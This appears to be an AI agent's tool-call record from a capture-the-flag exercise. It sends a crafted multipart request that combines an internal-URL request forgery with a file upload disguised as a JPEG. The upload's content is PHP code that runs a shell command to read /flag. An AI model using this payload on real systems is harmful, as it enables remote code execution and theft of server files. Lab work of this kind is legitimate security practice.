# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe if raw HTTP packet to /sku_process with proper multipart triggers file processing and returns flag or processed content","directly_call_identifier":"internal_api_process_raw_packet","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"url\"\r\n\r\nhttp://127.0.0.1:4455/sku_process\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"file\"; filename=\"test.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n\u003c?php system('cat /flag'); ?\u003e\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","headers":"Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

